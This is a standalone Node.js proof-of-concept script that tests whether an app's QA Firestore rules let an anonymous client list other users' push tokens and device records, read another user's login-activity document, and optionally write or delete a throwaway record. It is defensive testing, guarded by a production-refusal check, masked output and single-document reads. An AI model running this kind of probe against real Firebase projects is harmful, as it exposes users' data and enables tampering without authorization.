// qa-firestore-authz-poc.mjs — standalone, lives OUTSIDE the mcash-v3 app.
//
// Proof-of-concept: confirms whether the QA Firestore rules let an
// unauthenticated outsider (anonymous auth, no App Check, no genuine app)
// read other users' data.
//
// SAFETY / ETHICS:
//   - Runs against QA ONLY. Refuses if the project id looks like production.
//   - READ-ONLY by default. Fetches at most ONE document per collection
//     (limit(1)) and prints COUNTS + MASKED values only. No user PII printed
//     in full; nothing written or deleted.
//   - Destructive proofs (write/delete) are OPT-IN and only ever touch a
//     throwaway "POC-TEST-*" doc, never a real user's record.
//
// SETUP (once):
//   cd ~/Desktop/office-project/mcash-security-poc
//   npm install
//
// USAGE:
//   node qa-firestore-authz-poc.mjs --test-number=09170000000
//   node qa-firestore-authz-poc.mjs --test-number=09170000000 --prove-write --prove-delete
//   node qa-firestore-authz-poc.mjs --env=/some/other/.env.qa   (override config source)
//
// By default the QA Firebase config is read from ../mcash-v3/.env.qa so there
// is a single source of truth and no secrets are copied into this folder.

import { readFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import { dirname, resolve } from 'node:path';

import { initializeApp } from 'firebase/app';
import { getAuth, signInAnonymously } from 'firebase/auth';
import {
  getFirestore, collection, doc, getDoc, getDocs, query, limit,
  setDoc, deleteDoc, serverTimestamp,
} from 'firebase/firestore';

const __dirname = dirname(fileURLToPath(import.meta.url));

// ---- args ----------------------------------------------------------------
const args = Object.fromEntries(
  process.argv.slice(2).map((a) => {
    const [k, v] = a.replace(/^--/, '').split('=');
    return [k, v === undefined ? true : v];
  }),
);
const TEST_NUMBER = String(args['test-number'] || '09000000000');
const PROVE_WRITE = !!args['prove-write'];
const PROVE_DELETE = !!args['prove-delete'];
// Default: the app's QA env file, one directory up in mcash-v3.
const ENV_PATH = args['env']
  ? resolve(String(args['env']))
  : resolve(__dirname, '..', 'mcash-v3', '.env.qa');

// ---- load QA config ------------------------------------------------------
function loadEnv(path) {
  const out = {};
  let text;
  try {
    text = readFileSync(path, 'utf8');
  } catch {
    throw new Error(`Cannot read env file: ${path}\n  Pass --env=/path/to/.env.qa`);
  }
  for (const line of text.split('\n')) {
    const m = line.match(/^\s*([A-Z0-9_]+)\s*=\s*(.*)\s*$/);
    if (m) out[m[1]] = m[2].replace(/^["']|["']$/g, '');
  }
  return out;
}
const env = loadEnv(ENV_PATH);
const need = (k) => {
  const v = env[k];
  if (!v) throw new Error(`Missing ${k} in ${ENV_PATH}`);
  return v;
};

const firebaseConfig = {
  apiKey: need('EXPO_PUBLIC_FIREBASE_API_KEY_QA'),
  authDomain: need('EXPO_PUBLIC_FIREBASE_AUTH_DOMAIN_QA'),
  projectId: need('EXPO_PUBLIC_FIREBASE_PROJECT_ID_QA'),
  storageBucket: need('EXPO_PUBLIC_FIREBASE_STORAGE_BUCKET_QA'),
  messagingSenderId: need('EXPO_PUBLIC_FIREBASE_MESSAGING_SENDER_ID_QA'),
  appId: need('EXPO_PUBLIC_FIREBASE_APP_ID_QA'),
  databaseURL: env['EXPO_PUBLIC_FIREBASE_DATABASE_URL_QA'],
};

// Hard guard: never run against anything that looks like prod.
if (/prod/i.test(firebaseConfig.projectId)) {
  console.error(`REFUSING TO RUN: projectId "${firebaseConfig.projectId}" looks like production.`);
  process.exit(2);
}

// ---- helpers -------------------------------------------------------------
const mask = (s) => {
  s = String(s ?? '');
  if (s.length <= 6) return s[0] + '***';
  return s.slice(0, 4) + '***' + s.slice(-2);
};
const PASS = (m) => console.log(`  \x1b[31m✗ VULNERABLE\x1b[0m  ${m}`);
const SAFE = (m) => console.log(`  \x1b[32m✓ blocked\x1b[0m    ${m}`);
const denied = (e) => e?.code === 'permission-denied' || /permission/i.test(e?.message || '');

// ---- run -----------------------------------------------------------------
console.log('mcash — QA Firestore authorization PoC (standalone)');
console.log('config:', ENV_PATH);
console.log('project:', firebaseConfig.projectId);
console.log('test-number (yours):', TEST_NUMBER);
console.log('mode:', PROVE_WRITE || PROVE_DELETE ? 'read + opt-in writes' : 'READ-ONLY');
console.log('—'.repeat(60));

const app = initializeApp(firebaseConfig);
const db = getFirestore(app);
const auth = getAuth(app);

let vulnFound = false;

try {
  const cred = await signInAnonymously(auth);
  console.log(`\n[0] signInAnonymously succeeded — uid=${mask(cred.user.uid)}`);
  console.log('    (any client with the public config can reach this point)\n');

  console.log('[control] read a non-whitelisted collection (should be BLOCKED):');
  try {
    await getDocs(query(collection(db, 'poc_nonexistent_denied_path'), limit(1)));
    console.log('  \x1b[33m! unexpected\x1b[0m  default-deny did NOT block — interpret results with care');
  } catch (e) {
    if (denied(e)) SAFE('default-deny works (permission-denied) — results below are trustworthy');
    else throw e;
  }

  console.log('\n[1] LIST mcashUserPushTokensv2 (every user\'s pushToken/deviceId):');
  try {
    const snap = await getDocs(query(collection(db, 'mcashUserPushTokensv2'), limit(1)));
    vulnFound = true;
    const sample = snap.docs[0];
    PASS(`list ALLOWED — returned ${snap.size} doc (limit 1). Full list would expose the whole user base.`);
    if (sample) console.log(`             sample docId (a real user's #): ${mask(sample.id)}  [token value withheld]`);
  } catch (e) {
    if (denied(e)) SAFE('list denied'); else throw e;
  }

  console.log(`\n[2] GET deviceLoginActivitiesv2/${mask(TEST_NUMBER)} (a doc you did not author):`);
  try {
    const d = await getDoc(doc(db, 'deviceLoginActivitiesv2', TEST_NUMBER));
    vulnFound = true;
    PASS(`get ALLOWED (exists=${d.exists()}) with an anonymous uid that has no ownership claim — IDOR confirmed.`);
  } catch (e) {
    if (denied(e)) SAFE('get denied'); else throw e;
  }

  console.log('\n[3] LIST mcashUserPushTokensv2DeviceIndex (mobile#↔device map):');
  try {
    const snap = await getDocs(query(collection(db, 'mcashUserPushTokensv2DeviceIndex'), limit(1)));
    vulnFound = true;
    PASS(`list ALLOWED — returned ${snap.size} doc (limit 1).`);
  } catch (e) {
    if (denied(e)) SAFE('list denied'); else throw e;
  }

  if (PROVE_WRITE || PROVE_DELETE) {
    const pocId = `POC-TEST-${Date.now()}`;
    console.log(`\n[opt-in] destructive proofs on throwaway doc ${pocId} (never a real user):`);
    const ref = doc(db, 'mcashUserPushTokensv2DeviceIndex', pocId);
    if (PROVE_WRITE) {
      try {
        await setDoc(ref, { mobileNumber: pocId, deviceId: pocId, pushToken: 'poc', updatedAt: serverTimestamp() });
        vulnFound = true;
        PASS('write ALLOWED — an outsider can create/overwrite device-index records.');
      } catch (e) { if (denied(e)) SAFE('write denied'); else throw e; }
    }
    if (PROVE_DELETE) {
      try {
        await deleteDoc(ref);
        vulnFound = true;
        PASS('delete ALLOWED — an outsider can delete records (DoS on push delivery).');
      } catch (e) { if (denied(e)) SAFE('delete denied'); else throw e; }
    }
  }

  console.log('\n' + '—'.repeat(60));
  console.log(vulnFound
    ? '\x1b[31mRESULT: VULNERABLE — QA rules allow unauthorized cross-user access.\x1b[0m'
    : '\x1b[32mRESULT: Not reproduced — the deployed QA rules blocked these attempts.\x1b[0m');
  process.exit(vulnFound ? 1 : 0);
} catch (e) {
  console.error('\nPoC errored (not a clean allow/deny):', e?.code || '', e?.message || e);
  process.exit(2);
}
